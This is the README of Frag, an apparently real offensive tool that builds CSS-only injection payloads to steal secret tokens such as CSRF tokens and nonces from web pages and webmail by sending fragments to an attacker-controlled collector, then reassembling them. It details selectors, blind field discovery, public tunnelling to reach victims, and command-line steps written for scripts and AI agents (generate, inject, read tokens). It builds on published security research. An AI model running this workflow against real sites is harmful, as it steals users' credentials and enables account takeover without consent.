<p align="center">
  <img src="graphics/frag.png" alt="frag" width="500">
</p>

<p align="center"><em>CSS token exfiltration tool</em></p>

## What is Frag?

Frag is a tool for extracting secret tokens from web pages using only CSS — no JavaScript required. It generates CSS payloads that use attribute selectors and `background-image` URLs to exfiltrate overlapping token fragments to an attacker-controlled server, then reconstructs the full token using De Bruijn graph traversal and Eulerian path algorithms.

This is useful in contexts where CSS injection is possible but JavaScript is blocked — such as webmail clients, HTML email rendering, or pages with strict Content Security Policies.

Frag extracts lowercase hex tokens (`0-9a-f`), and also mixed-case alphanumeric (`A-Za-z0-9`), base64 (`A-Za-z0-9+/=`) and base64url (`A-Za-z0-9-_`) tokens. See [Charsets](#charsets).

## How it works

1. **Fragment exfiltration** — CSS attribute selectors (`*=`) test the token's attribute for every short window of characters, and each one it contains fires its own `background-image` request to your server. Longer windows say more about the token's order, but there are far more of them, so they are spread over a few thousand groups that share a request. A few more rules (`^=`/`$=`, or `*=` with the known surrounding text) leak the token's first and last two characters.

2. **Reconstruction** — A long window is only possible if every shorter window inside it leaked, so a group's request nearly always points at a single window. Frag builds the token one character at a time, keeping only tokens of the configured length that match the leaked start and end and contain nothing but those windows.

3. **Noise handling** — Charset characters from the rest of the attribute (e.g. `bac` in `callback`, or junk query parameters) also leaks and can link into the token. Candidates are ranked by how cheaply the windows they leave unused can be explained as one contiguous run of junk, so junk is left over rather than spliced into the token.

4. **Ambiguity reporting** — Only which windows are present leaks, not their order or count, so different tokens can leak identical data. When that happens every equally plausible token is listed as a candidate rather than one being picked at random.

### Window size

The window size trades CSS size against accuracy. Measured on random hex tokens in an anchor href followed by random hex junk:

| Window | CSS | Single correct guess, 12 chars | 24 chars | 40 chars | 64 chars |
|---|---|---|---|---|---|
| 4 chars (default) | ~1.39 MB | 100% | 100% | 99.4% | ~97% |
| 3 chars | ~240 KB | ~97% | ~72% | ~30% | ~2% |

With 3-char windows the real token is still in the candidate list ~98% of the time at 40 chars; it just isn't the only answer. CSS size also grows with the length of your server's origin, since it appears in every rule.

**Groups.** A rule with its own property and URL costs about 50 bytes, but one more attribute test in an existing rule only about 14. So the 4-char payload leaks all 4,096 3-char windows one by one, and spreads the 65,536 4-char windows over 4,096 groups. Each group is one rule, `:is([href*=abcd],[href*=c2e1],…)`, and one request, `/g/<group>`. Groups are assigned by hash. With the 3-char windows known, only about 40–100 of the 4-char windows are possible in a typical value, so two of them rarely share a group. When they do, at least one is there and the solver allows for either. Accuracy matches a payload with a request per window at 40% of the size, and Chrome handles it much faster: 0.05 s of style work instead of 7 s for the anchor preset, and under 1 s instead of 6 s for a hidden input on a page with 600 ordinary rows.

Unmatched probes contribute no background layer: each matched custom property contains `url(...),`, and the background joins empty fallbacks such as `var(--a,)var(--b,)none`. Frag conservatively retains its limit of 25,000 probe references per box, introduced after large background lists crashed Chrome. Targeted payloads and single blind fields fit on the element itself. Blind payloads with several fields on one element also use its `::before`/`::after`, replacing any existing pseudo-element content.

CSS sizes above are UTF-8 bytes (decimal KB/MB) for the anchor preset with an HTTP `127.0.0.1:3000` collector. A longer collector address adds about 8 KB per character. With `localhost:3000`, which must keep its hostname, the targeted payload is ~1.43 MB (four characters) or ~260 KB (three characters).

If the target page and the collector use the same scheme, leaving `http:` or `https:` out of the URLs (`url(//127.1:3000/abc)`) saves another 1–5% (up to 9% with 3-char windows). Turn it on with **drop http(s):** in the UI or `--drop-scheme` on the command line. It is off by default because on a page with the other scheme, or a `file://` page, the requests go to the wrong place and nothing is extracted.

### Charsets

Non-hex charsets leak every 2-char window with its letter case (`/aB`), 3,844–4,225 rules, and spread their 3-char windows over 8,192 groups. There are two ways to match those:

- **Case-insensitive** (default, `[href*=abc i]`). There are 36³–39³ windows. They reconstruct the token in lowercase exactly as hex does, then each letter's case is chosen so that every pair in the cased token leaked. A casing that leaves the token's own leaked pairs unexplained ranks lower. Pairs from the known surrounding text are expected leftovers.
- **Exact case** (`[href*=aBc]`). There are 62³–65³ windows, so the payload is about 2.6 times the size. There is no case left to resolve and far fewer windows repeat, so long tokens nearly always have a single answer. Choose **3 chars, exact case** in the UI or `--exact` on the command line.

A `/` in a leaked chunk is sent as `%2F` so it stays in one path segment. Non-hex charsets only offer 3-char windows: there are 1.7M+ 4-char ones. The start and end rules match up to 8 characters of the known text around the token rather than 2, because a bigger alphabet would also match elsewhere in the URL, e.g. `n=lo` in `&operation=login`.

Measured on random tokens in the anchor preset (with and without random junk in the same charset after the href) and in a hidden input (`test/stitch.test.js`):

| Charset | Windows | CSS (anchor / hidden) | Single correct guess, 40 chars | 64 chars | Token listed, 8–40 chars |
|---|---|---|---|---|---|
| alphanumeric | default | ~1.37 / 1.52 MB | ~90–97% | ~71–78% | 100% |
| alphanumeric | exact case | ~3.64 / 3.99 MB | ~99% | ~95–97% | 100% |
| base64 | default | ~1.59 / 1.76 MB | ~93–95% | ~73–80% | 97–100% |
| base64 | exact case | ~4.15 / 4.53 MB | ~99% | ~93–95% | 100% |
| base64url | default | ~1.50 / 1.67 MB | ~95% | ~75–80% | 100% |
| base64url | exact case | ~3.95 / 4.32 MB | ~99% | ~95% | 100% |

Without exact case, ties (e.g. a lowercase copy of part of the token elsewhere in the attribute) come back as candidates. If no casing fits at all, e.g. because a pair request was lost, the token is returned in lowercase and flagged as such. Base64 inside URLs is often percent-encoded (`%2B`, `%2F`, `%3D`), which these windows won't match, so use base64url or another field there.

When testing in the UI, inject each payload into a fresh page: a browser won't re-request an image URL it already loaded in the same page, and the payloads share most of their URLs.

The targeted mode and blind recon mode treat a quiet gap of one second as the boundary between extractions: the server waits for that gap before stitching, and the first request after it starts a fresh extraction. One-shot mode also waits for a quiet gap before stitching, but keeps hits across gaps so a delayed lane cannot erase an earlier one. Reset or reconfigure one-shot mode before a separate injection.

### Accuracy by token length

The rates above average over a range of lengths, but accuracy depends strongly on how long the token is — and for 3-char hex it falls off sharply past ~24 characters. The table below breaks it out. Each cell is `single% (listed%)`: **single** is how often Frag returns exactly one answer and it is the real token; **listed** is how often the real token is among the returned candidates (so the gap between them is how often it comes back as one of several equally plausible answers). Measured over 200 random tokens per cell in the anchor preset (with and without random same-charset junk after the href) and in a hidden input; non-hex charsets use 3-char windows, matched case-insensitively or exactly. Regenerate from the same leak/stitch pipeline as `test/stitch.test.js` (seed `0xabcd`).

| Field | Charset | Window | 8 | 16 | 24 | 32 | 40 | 64 |
|---|---|---|---|---|---|---|---|---|
| anchor | hex | 4-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) |
| anchor + junk | hex | 4-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 97 (100) |
| hidden input | hex | 4-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) |
| anchor | hex | 3-char | 100 (100) | 99 (100) | 89 (100) | 67 (100) | 46 (100) | 3 (91) |
| anchor + junk | hex | 3-char | 100 (100) | 92 (100) | 71 (100) | 51 (100) | 30 (96) | 2 (61) |
| hidden input | hex | 3-char | 100 (100) | 99 (100) | 89 (100) | 67 (100) | 46 (100) | 3 (91) |
| anchor | alphanumeric | 3-char | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 97 (100) | 74 (95) |
| anchor + junk | alphanumeric | 3-char | 99 (100) | 99 (100) | 99 (100) | 98 (100) | 90 (100) | 71 (97) |
| hidden input | alphanumeric | 3-char | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 97 (100) | 78 (100) |
| anchor | alphanumeric | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 95 (100) |
| anchor + junk | alphanumeric | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 97 (100) |
| hidden input | alphanumeric | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 95 (100) |
| anchor | base64 | 3-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 94 (100) | 73 (92) |
| anchor + junk | base64 | 3-char | 98 (100) | 98 (100) | 99 (100) | 94 (100) | 93 (97) | 73 (97) |
| hidden input | base64 | 3-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 95 (100) | 80 (100) |
| anchor | base64 | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 93 (99) |
| anchor + junk | base64 | 3-char, exact | 100 (100) | 99 (100) | 100 (100) | 100 (100) | 100 (100) | 94 (99) |
| hidden input | base64 | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 95 (100) |
| anchor | base64url | 3-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 95 (100) | 77 (97) |
| anchor + junk | base64url | 3-char | 98 (100) | 98 (100) | 99 (100) | 94 (100) | 96 (100) | 75 (99) |
| hidden input | base64url | 3-char | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 95 (100) | 80 (100) |
| anchor | base64url | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 95 (100) |
| anchor + junk | base64url | 3-char, exact | 100 (100) | 99 (100) | 100 (100) | 100 (100) | 99 (100) | 96 (100) |
| hidden input | base64url | 3-char, exact | 100 (100) | 100 (100) | 100 (100) | 100 (100) | 99 (100) | 95 (100) |

What the breakdown shows:

- **4-char hex barely depends on length.** It returns the one correct token up to 40 characters and only begins listing a few candidates for the longest, repeat-prone 64-character tokens — where the real token is still always listed.
- **3-char hex is the length-sensitive case.** It is reliable to ~16 characters, then the single-answer rate drops quickly (89 → 46% from 24 to 40 characters, and near zero at 64) as more tokens leak identical window sets. The token usually stays *listed* until 64 characters, where junk after it can finally push it out of the capped candidate list.
- **Non-hex charsets hold up far better than 3-char hex** despite also using 3-char windows, because the 36–39-symbol case-insensitive alphabet is about as sparse as 4-char hex. They stay at 90% or more single through 40 characters, tapering to ~71–80% at 64; the real token is listed ~92–100% of the time.
- **Exact case all but removes the drop-off**: 99% single at 40 characters and ~93–97% at 64.
- **Random junk after the token** (extra URL parameters in the same charset) is the main thing that erodes accuracy, since a chance overlap can let the token's tail trade places with a junk run. It is most visible in the 3-char hex `anchor + junk` row.

Cells have a resolution of about ±3 points at 200 samples, so treat small cell-to-cell differences as noise.

## Blind mode

Blind mode extracts tokens from a page you don't have selectors for. It only uses `background-image` requests, so it works where `@import` is blocked. Without `@import` there's no recursion: each injection is one static stylesheet. Blind mode offers two methods, chosen with the **one-shot** / **recon (multi-step)** switch:

| Method | Injections | Best for |
|---|---|---|
| One-shot | 1 | One field per kind from a shortlist of names; charsets of whole values detected automatically |
| Recon (multi-step) | 2: discover, then extract | Several fields of the same kind, any wordlist name, per-field charsets, exact-case windows |

### One-shot

**One-shot mode** combines discovery and extraction probes in one static stylesheet: copy it, inject it once, and read the results. By default it searches hidden inputs with five common names (`csrf`, `csrf_token`, `token`, `authenticity_token`, `nonce`). You can enable meta tags, URL parameters and `data-*` attributes, choose up to eight names per kind from the built-in wordlists, and choose links, form actions or both for URLs. For URL parameters, select the likely charset and window size before copying. Input, meta and selected `data-*` values use one shared alphabet that covers hex, alphanumeric, base64 and base64url; discovery hits tell the solver which narrower charset to use.

The default one-shot payload is about 3.3 MB with a local collector. Enabling more kinds adds substantial CSS and can take much longer on busy pages: all of them together are roughly 26 MB, which may exceed an injection point's size limit. Most of that is `data-*`, as every attribute name needs its own test for every window; without it the total is about 10 MB. Each kind shares one extraction lane (`input`, `meta`, `a` URL parameter, `form` URL parameter and `data-*`). If more than one field name of the same kind is present, their fragments may mix, so Frag reports the names as a collision instead of assigning a token to the wrong field. Empty whole-value fields are ignored in this collision check. Multiple elements with the *same* name can still mix, as in the existing blind flow. URL parameter values cannot be classified by the discovery probes because the surrounding URL contains other characters, so choose their charset before injection; hex is the default. Names outside the selected shortlist require changing it or using recon mode. Hosts must render, and the shared hidden-input lane uses `html:has()`.

One-shot whole-value lanes use case-insensitive 3-character windows for any charset, plus 4-character hex windows, so long hex values usually have a single answer. For URL parameters, choose the window size along with the charset. For exact-case windows on other values, use recon mode.

### Recon (multi-step)

Recon mode handles several fields of the same kind and lets you choose each field's charset individually:

1. **Recon** (~129 KB). Wordlist probes report:
   - which fields exist: hidden/other inputs by `name`, `<meta name>`, `?name=` params in `a[href]` and `form[action]`, and `data-*` attributes
   - which element can host the extraction requests
   - which charset each input, meta and data value looks like. A value is in a charset if it contains none of a list of common characters that rule it out. Only hex, base64 and base64url are probed: a value that passes both base64 tests contains none of `-_/+=`, so it is alphanumeric. URL param values aren't probed, so you pick their charset.

   CSS can't enumerate attribute names or read values, so names can only come from the wordlists in `public/blind.js`. A hidden input whose name isn't listed is flagged but can't be extracted.

2. **Extract**. Pick fields from the recon results, adjust each field's charset if needed, and frag builds a payload for them. It's like targeted mode, but every URL is namespaced by field (`/<id>/abc`). That's because the browser only loads an identical URL once, so windows from different fields would otherwise be indistinguishable. The token length isn't known, so the solver tries a range of lengths:
   - **Whole values** (input, meta, data-\*): the shortest token that uses every leaked window.
   - **URL params**: candidates are ranked by how many characters they need for the token plus the junk around it. These payloads also leak where each param value starts (`=ab`) and every possible end (`ab&`, `ab#`, end of URL). Leftovers that start or end mid-value then count against a candidate.

Usage: switch the UI to **blind** and pick a method. For **one-shot**, copy the one-shot payload and inject it. For **recon (multi-step)**, copy the recon payload and inject it (this starts a fresh recon), then pick the discovered fields, copy the extract payload and inject that. Switch to recon when one-shot reports a collision, or when you need a field outside the shortlist or exact-case windows. The test area has a sample page with one field of each kind.

### Hosts

Hidden inputs and `<meta>` don't render, so their requests need another element:

| Field | Host | Notes |
|---|---|---|
| input in a rendered form | `form:has(>input[name=… i][value*=…])` | Fast (~0.1 s) |
| other inputs | `html:has(input[…])` | Cost grows with page size (~0.8 s for 4-char windows on a 3,000-element page) |
| meta | the meta itself, with `head,meta{display:block}` | |
| `a`/`form` params, `data-*` | the element itself | |

Recon checks the form host by firing its probe *from* the form, so a `display:none` form isn't used. Each kind of host is one element plus its `::before`/`::after`. That holds about nine 4-char hex fields or six non-hex ones. When a kind is full, inputs and data attributes fall back to `html`, and if nothing fits frag asks you to use a separate pass. Hosts replace the background, and `::before`/`::after`, of the elements they're on.

### Accuracy and size

Measured with random tokens and unknown length (`test/blind.test.js`). The URL-param case has random junk params in the same charset before and after the token.

| Field | Charset / window | CSS per field | Single correct guess | Token listed |
|---|---|---|---|---|
| input / meta / data | hex, 4 chars | ~1.6–2.0 MB | ~97% (6–64 chars) | 100% |
| input / meta / data | hex, 3 chars | ~0.27–0.30 MB | ~63% (6–40 chars) | ~99% |
| input / meta / data | non-hex | ~1.5–2.1 MB | ~83–86% (6–64 chars) | 100% |
| input / meta / data | non-hex, exact case | ~4.0–6.4 MB | ~94% (6–64 chars) | 100% |
| URL param with junk | hex, 4 chars | ~1.5–1.6 MB | ~79% (8–64 chars) | ~100% |
| URL param with junk | hex, 3 chars | ~0.32–0.33 MB | ~23% (8–24 chars) | ~93% |
| URL param with junk | non-hex | ~1.7–2.1 MB | ~38–52% (8–40 chars) | ~94–99% |
| URL param with junk | non-hex, exact case | ~4.0–5.1 MB | ~62–81% (8–40 chars) | ~98–100% |

With a non-hex charset most of the URL leaks as junk too (`https`, `example`, `callback`…), so URL params are ambiguous more often.

A whole value that repeats a substring (e.g. `fffff`) leaks the same windows as one with fewer repeats, so every length that fits is listed, shortest first. URL params are ambiguous more often because a chance overlap can let the token's tail swap with a junk param's. Both splits then fit the leaked data equally well, so both are listed.

### Chrome behaviour this relies on

- A stylesheet with more than 2^18 (262,144) rules is silently ignored, so a payload that large would be split over multiple `<style>` elements.
- Flat rules keep attribute tests inside `:is()` to avoid Chrome's slow stylesheet construction for top-level attribute selectors. Nested extraction rules that test for a single window use `&[href*=abc]`: an additional `:is()` around those did not improve Chrome timings and costs five bytes per rule.
- Sibling hosts (`input[…] ~ *`) put every rule in Chrome's universal bucket and hung the tab on a 3,000-element page. Blind mode doesn't use them.

## Features

- Web UI for configuration, payload generation, and live token display
- Support for anchor elements (`<a href="...">`) and hidden inputs (`<input type="hidden">`)
- Hex, alphanumeric, base64 and base64url tokens, letter case included
- Two copy modes: HTML (for pasting into contenteditable test pages) and plain text (for exploitation)
- Sample token with test HTML for verifying payloads in-browser
- Automatic stitching once a burst of requests has finished
- Blind mode: discovers fields from wordlists and extracts tokens of unknown length without selectors
- Command line with JSON output for scripts and agents
- Optional Cloudflare quick tunnel, for pages on other networks

## Getting started

```bash
npm install
npm start
```

Frag asks which port to use (3000 by default) and whether to open a [tunnel](#reaching-other-networks). Then visit the address it prints, `http://localhost:3000`, in your browser.

To answer in advance, pass `--port N` and `--tunnel` or `--no-tunnel`, e.g. `npm start -- --port 4000 --no-tunnel`. Without a terminal, it doesn't ask and uses the defaults: port 3000 and no tunnel. To run it in the background from a terminal, pass both or use `frag serve &`, as a background process can't ask.

Generated collector URLs use the shortest spelling of an HTTP IPv4 address, keeping the port: `127.0.0.1` becomes `http://127.1:3000`, and `192.168.1.10` becomes `http://3232235786:3000`. Browsers normalize these to the same origin. `localhost` is preserved because it is a distinct origin for CSP and may resolve to IPv6. HTTPS collectors, other hostnames and IPv6 addresses are also preserved.

### Reaching other networks

A payload sends what it finds to the address in its CSS, so the browser rendering it has to be able to reach that address. If it's on another network, Frag can open a [Cloudflare quick tunnel](https://developers.cloudflare.com/tunnel/get-started/quick-tunnels/): a temporary public `https://….trycloudflare.com` address, which payloads then use automatically. Answer yes when Frag asks, or start it with `npm start -- --tunnel`. It needs [`cloudflared`](https://developers.cloudflare.com/tunnel/downloads/) installed (or its path in `FRAG_CLOUDFLARED`), but no Cloudflare account.

**A tunnel forwards requests from the internet to your machine** for as long as Frag runs. Its address is in the CSS, so the target can see it. Only the requests that payloads make are accepted through it. The UI, the API and the extracted tokens are only served on the local port. Anyone with the address can still send made-up fragments, which could spoil an extraction.

Frag checks that requests to the tunnel really arrive, and warns you if they don't. New addresses can take a minute to work. If one never does, restart Frag for another.

The address is new each time, so payloads made for an earlier tunnel stop working. If you have a public address of your own, use `--collector` on the [command line](#command-line) instead.

#### Request limit

Quick tunnels allow 200 requests in progress at once, and reject any more with a `429`. Frag never sees a rejected request, and losing even one can leave a token incomplete or unrecoverable. A payload sends about two requests per character of the value it tests, including the rest of the URL for links:

| Extraction | Requests |
|---|---|
| 40-character token in a hidden input | ~80 |
| 64-character token in a hidden input | ~130 |
| 40-character token in a link | ~80 (hex), ~185 (base64url) |
| 64-character token in a link with 64 characters of junk | ~250 (hex), ~355 (base64url) |
| Blind recon | ~10 |
| Blind one-shot, default | ~90 |
| Blind extraction of four fields | ~490 |

These are totals. A browser only has some of them in progress at a time, so a single page load should fit even when its total is over 200, but several loads at the same moment share the limit. If tokens come back incomplete through a tunnel, use 3-character windows for hex (half the requests, but more ambiguous), extract blind fields one at a time, or use a public address of your own.

### Configuration

Use the web UI to configure:

| Field | Description |
|-------|-------------|
| **type** | Element type — Anchor or Hidden Input |
| **selector** | CSS selector matching the target element |
| **attr** | Attribute containing the token |
| **name** | Display name for the token |
| **start** | Known text immediately before the token |
| **end** | Known text immediately after the token |
| **length** | Expected token length |
| **charset** | hex (`0-9a-f`), alphanumeric (`A-Za-z0-9`), base64 (`A-Za-z0-9+/=`) or base64url (`A-Za-z0-9-_`). See [Charsets](#charsets) |
| **window** | Hex: 4 chars (~99% accurate, ~1.4–1.5 MB) or 3 chars (~240–290 KB, longer tokens may give candidates). Other charsets: 3 chars (~1.4–1.8 MB), or 3 chars with exact case (~3.6–4.5 MB, far fewer candidates) |
| **host** | Hidden inputs only: which element fires the requests. `html:has()` (default) hosts on the root via `html:has(input…)`, which survives a missing or non-rendering next sibling, at the cost of one `:has()` test per rule. `next sibling (+)` uses `input+*` — smallest, but fails if the input has no rendering next sibling (e.g. it's the last child or another non-rendering element follows it). Anchors render themselves, so this is ignored for them. |

### Command line

Both modes are also available from the command line as `frag` (without the UI's sample tokens and test area), designed for scripts and AI agents: it never prompts, prints one JSON object on stdout (errors go to stderr) and writes payloads to a file rather than the terminal. Run it as `node bin/frag.js`, or `npm link` once to put `frag` on your `PATH`. `frag --help` documents every command and option.

Start the collector in the background, then run each step as its own command:

```bash
frag serve &

# Targeted: known selector, surrounding text and length
frag payload --selector 'a[href*="token="]' --start 'token=' --end '&operation=login' --length 40 --out payload.html
# ...inject payload.html...
frag token --wait 60

# Blind, one injection
frag blind one-shot --out payload.html
# ...inject payload.html...
frag blind tokens --wait 60

# Blind, two injections
frag blind recon --out recon.html
# ...inject recon.html...
frag blind fields --wait 60
frag blind extract --all --out payload.html     # or --field input:csrf --field a:code:alnum
# ...inject payload.html...
frag blind tokens --wait 60
```

- **Addresses**: commands use the collector at `http://127.0.0.1:3000`; change it with `--server` or `FRAG_SERVER` (and `frag serve --port`). If the browser rendering the payload reaches the collector at a different address, pass that as `--collector https://…` when writing the payload, or start the collector with `frag serve --tunnel` to open a [tunnel](#reaching-other-networks) and use its address. `frag serve` never asks about this, so agents should ask the user first. `--drop-scheme` makes payloads smaller when the target page uses the same scheme.
- **Letter case**: `--exact` makes non-hex payloads larger, but usually gives long tokens a single answer.
- **Ambiguity**: every recovered token has an `ambiguous` flag. When it is true, `token` is only the first of the equally plausible `candidates`.
- **State**: the collector holds one targeted and one blind configuration, shared with the web UI. Writing a payload replaces that mode's configuration and results.

| Exit code | Meaning |
|---|---|
| 0 | Success (check `ambiguous`) |
| 1 | Error, e.g. the collector isn't running |
| 2 | Bad usage |
| 3 | No result yet, or `--wait` ran out |
| 4 | Requests arrived, but no token could be recovered from them |

### Testing

```bash
npm test
```

`test/tunnel.test.js` uses a stand-in for `cloudflared`, so the tests never open a real tunnel.

The tests generate random tokens of every length from 6 to 40 in each charset, embed them in anchors (with and without random junk on the end of the href) and hidden inputs, work out which requests the real CSS payload (`public/payload.js`) would trigger, and check the stitched result. `test/blind.test.js` does the same for blind mode. It evaluates the recon and extract rules against a small model of a page (`test/blind-helpers.js`), from the same rule data the CSS is rendered from. Runs are seeded; use `FRAG_SEED=<n> npm test` to try a different set of tokens.

`npm test` also runs actual Chrome rendering and HTTP-request checks (or run them alone with `npm run test:browser`). Chrome/Chromium is detected in common macOS/Linux locations; set `CHROME_BIN` for another installation. When no browser is found the checks are skipped so the portable suite still passes; set `FRAG_REQUIRE_BROWSER=1` (e.g. in CI, alongside an installed Chrome) to make a missing browser a failure instead.

The browser checks use an isolated temporary browser profile and a local HTTP server. They cover both window sizes, every charset with and without exact case (stitching each mixed-case token from the requests Chrome actually made), all extraction hosts, recon retained during extraction, every input/meta recon name with mixed values, escaped values, compact property names, URL separators and case, empty and repeated matches, shared hosts, stylesheet splitting and same-origin CSP with a localhost collector. They compare parsed probes, computed backgrounds and received requests with the expected fragments.

### Usage

1. Configure the target element and token parameters (changes apply to the server automatically)
2. Copy the generated CSS payload
3. Inject the CSS into the target page
4. Watch the token appear in the terminal as chunks arrive

## Background

The original concept for CSS-only token exfiltration was developed by [Gareth Heyes](https://portswigger.net/research/css-the-bomb-inside-your-inbox), demonstrating how CSS attribute selectors and background image requests could be weaponised to steal tokens from webmail clients — without any JavaScript. The initial technique worked for short tokens but required very large stylesheets (~258 MB for a 12-character hex token).

[Alex Craig](https://portswigger.net/research/smashing-the-token-limit) dramatically improved the technique by reframing extraction as overlap-based reconstruction using graph theory. By using overlapping fragment chunks instead of brute-forcing individual characters, Alex reduced the CSS size by over 1,000x for 12-character tokens (down to ~1.33 MB at 99% success rate) and scaled the approach to extract tokens of 210+ hex characters within the original byte budget.

## Credits

- **Gareth Heyes** — Original concept, initial research ([CSS: the bomb inside your inbox](https://portswigger.net/research/css-the-bomb-inside-your-inbox)), and tool author
- **Alex Craig** — Overlap-based reconstruction technique, validation framework, and scalability improvements ([Smashing the token limit](https://portswigger.net/research/smashing-the-token-limit))
